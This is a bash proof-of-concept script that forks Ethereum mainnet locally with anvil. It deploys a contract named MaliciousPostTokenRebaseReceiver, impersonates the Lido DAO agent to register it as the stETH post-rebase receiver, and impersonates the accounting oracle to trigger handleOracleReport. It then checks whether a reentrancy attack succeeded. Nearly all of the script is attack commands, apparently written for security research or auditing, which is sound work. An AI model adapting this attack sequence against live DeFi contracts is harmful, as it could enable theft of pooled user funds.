#!/bin/bash

set -e

cd "$(dirname "$0")/../.."

LIDO_STETH="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"
LIDO_LOCATOR="0xC1d0b3DE6792Bf6b4b37EccdcC24e45978Cfd2Eb"
MAINNET_RPC="${MAINNET_RPC:-https://eth.llamarpc.com}"
FORK_PORT="8546"
FORK_RPC="http://127.0.0.1:$FORK_PORT"
PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"

if ! pgrep -f "anvil.*--port $FORK_PORT" > /dev/null; then
    anvil --fork-url $MAINNET_RPC --port $FORK_PORT --code-size-limit 50000 > /tmp/anvil_attack_fork.log 2>&1 &
    sleep 5
fi

cast call $LIDO_STETH "getTotalPooledEther()" --rpc-url $FORK_RPC

cast call $LIDO_STETH "getTotalShares()" --rpc-url $FORK_RPC

BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)
ARGS=$(cast abi-encode "constructor(address)" $LIDO_STETH)
MALICIOUS_OUTPUT=$(cast send --rpc-url $FORK_RPC --private-key $PRIVATE_KEY --create "${BYTECODE}${ARGS:2}")
MALICIOUS=$(echo "$MALICIOUS_OUTPUT" | grep "contractAddress" | awk '{print $2}')

cast call $MALICIOUS "reentrancyCount()" --rpc-url $FORK_RPC

LIDO_DAO_AGENT="0x3e40D73EB977Dc6a537aF587D48316feE66E9C8c"

cast rpc anvil_impersonateAccount $LIDO_DAO_AGENT --rpc-url $FORK_RPC

cast rpc anvil_setBalance $LIDO_DAO_AGENT 0x56BC75E2D63100000 --rpc-url $FORK_RPC

cast call $LIDO_LOCATOR "postTokenRebaseReceiver()(address)" --rpc-url $FORK_RPC

cast send $LIDO_LOCATOR "updatePostTokenRebaseReceiver(address)" $MALICIOUS --rpc-url $FORK_RPC --from $LIDO_DAO_AGENT --unlocked

cast call $LIDO_LOCATOR "postTokenRebaseReceiver()(address)" --rpc-url $FORK_RPC

ACCOUNTING_ORACLE=$(cast call $LIDO_LOCATOR "accountingOracle()(address)" --rpc-url $FORK_RPC)

cast rpc anvil_impersonateAccount $ACCOUNTING_ORACLE --rpc-url $FORK_RPC

cast rpc anvil_setBalance $ACCOUNTING_ORACLE 0x56BC75E2D63100000 --rpc-url $FORK_RPC

BLOCK_TIMESTAMP=$(cast block latest --rpc-url $FORK_RPC --json | grep -o '"timestamp":"[^"]*"' | cut -d'"' -f4)

cast send $LIDO_STETH "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256[],uint256)" $BLOCK_TIMESTAMP 86400 0 8645215876119150636182405 0 0 0 "[]" 0 --rpc-url $FORK_RPC --from $ACCOUNTING_ORACLE --unlocked --gas-limit 30000000

cast call $MALICIOUS "reentrancyCount()" --rpc-url $FORK_RPC

cast call $MALICIOUS "attacked()" --rpc-url $FORK_RPC










